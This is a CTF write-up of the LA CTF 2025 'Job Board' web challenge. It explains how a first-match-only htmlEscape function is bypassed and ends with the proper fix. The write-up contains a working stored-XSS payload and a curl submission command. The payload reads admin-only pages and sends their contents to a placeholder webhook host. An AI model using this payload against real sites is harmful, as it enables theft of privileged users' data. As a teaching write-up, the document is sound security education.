# Job Board Writeup - LA CTF 2025

**Category:** Web
**Points:** 170
**Solves:** 107
**Author:** r2uwu2

## The Challenge

> I heard you were looking for a job.
>
> Too bad the one that gives you the secret flag is private.

We're given a job board website and an admin bot. The hint tells us there's a "private" job that contains the flag, but we can't see it. Classic XSS challenge setup - we need to trick the admin into leaking the flag to us.

## Poking Around

First, let's see what we're working with. The site has:
- A list of public jobs ("Junior CTFer", "Senior CTFer")
- Job application forms where you enter your name, email, and why you want the job
- A login page (for recruiters only)
- An admin bot that will "view your job application"

When you submit a job application, you get a unique URL like `/application/some-uuid-here` that displays your application details.

## Finding the Bug

Looking at the source code, there's a function called `htmlEscape()` that's supposed to prevent XSS:

```javascript
function htmlEscape(s, quote=true) {
  s = s.replace("&", "&amp;");
  s = s.replace("<", "&lt;");
  s = s.replace(">", "&gt;");
  if (quote) {
    s = s.replace('"', "&quot;");
    s = s.replace('\'', "&#x27;");
  }
  return s;
}
```

Looks safe right? WRONG.

Here's the thing about JavaScript's `String.replace()` - when you use a string as the first argument (not a regex), **it only replaces the first occurrence**.

So if your input is `<<script>alert(1)</script>`:
1. First `<` becomes `&lt;`
2. But the second `<` stays as `<`!

Result: `&lt;<script>alert(1)</script>` - our script tag is unescaped!

## The Exploit

To bypass all the escaping, we just need to "sacrifice" the first occurrence of each special character. Our payload prefix is:

```
<>"'
```

This consumes:
- First `<` → `&lt;`
- First `>` → `&gt;`
- First `"` → `&quot;`
- First `'` → `&#x27;`

Everything after that is unescaped. So we can inject:

```html
<>"'<script>...our evil code...</script>
```

And it becomes:

```html
&lt;&gt;&quot;&#x27;<script>...our evil code...</script>
```

The browser renders the escaped chars as text, but executes our script tag!

## Stealing the Flag

Now we need to write JavaScript that:
1. Fetches the homepage `/` (which shows private jobs when logged in as admin)
2. Finds all job links
3. Fetches each job page
4. Sends us the one containing the flag

Here's the payload:

```javascript
<>"'<script>
var x=new XMLHttpRequest();
x.open("GET","/",false);
x.send();
var jobs=x.responseText.match(/job\/[a-f0-9-]+/g);
for(var i=0;i<jobs.length;i++){
  var y=new XMLHttpRequest();
  y.open("GET","/"+jobs[i],false);
  y.send();
  if(y.responseText.indexOf("lactf")>-1){
    new Image().src="https://YOUR-WEBHOOK-URL?f="+encodeURIComponent(y.responseText);
  }
}
</script>
```

We use `new Image().src` for exfiltration because it bypasses CORS restrictions (unlike `fetch()`).

## Putting It Together

1. **Set up a webhook** at https://webhook.site to receive the flag

2. **Submit a malicious job application:**
```bash
curl -X POST "https://job-board.chall.lac.tf/application/25f567fd-ef63-42c5-9044-6f81a5bc6b0f" \
  -d "name=Hacker" \
  -d "email=hacker@test.com" \
  --data-urlencode "why=<>\"'<script>var x=new XMLHttpRequest();x.open('GET','/',false);x.send();var jobs=x.responseText.match(/job\/[a-f0-9-]+/g);for(var i=0;i<jobs.length;i++){var y=new XMLHttpRequest();y.open('GET','/'+jobs[i],false);y.send();if(y.responseText.indexOf('lactf')>-1){new Image().src='https://YOUR-WEBHOOK?f='+encodeURIComponent(y.responseText);}}</script>"
```

3. **Get the application URL** from the response (something like `/application/uuid-here`)

4. **Send it to the admin bot** at https://admin-bot.lac.tf/job-board

5. **Check your webhook** - the flag arrives in the `f` parameter!

## The Flag

```
lactf{c0ngr4ts_0n_y0ur_n3w_l7fe}
```

## TL;DR

- JavaScript's `String.replace()` with a string only replaces the FIRST match
- Prefix your XSS with `<>"'` to consume the first escapes
- Everything after that is unescaped = free XSS
- Use the XSS to make the admin fetch the private job and exfiltrate the flag

## Lessons Learned

If you're escaping HTML in JavaScript, always use regex with the global flag:

```javascript
s = s.replace(/&/g, "&amp;");  // Note the /g flag!
s = s.replace(/</g, "&lt;");
s = s.replace(/>/g, "&gt;");
```

Or better yet, use a well-tested library instead of rolling your own sanitization.
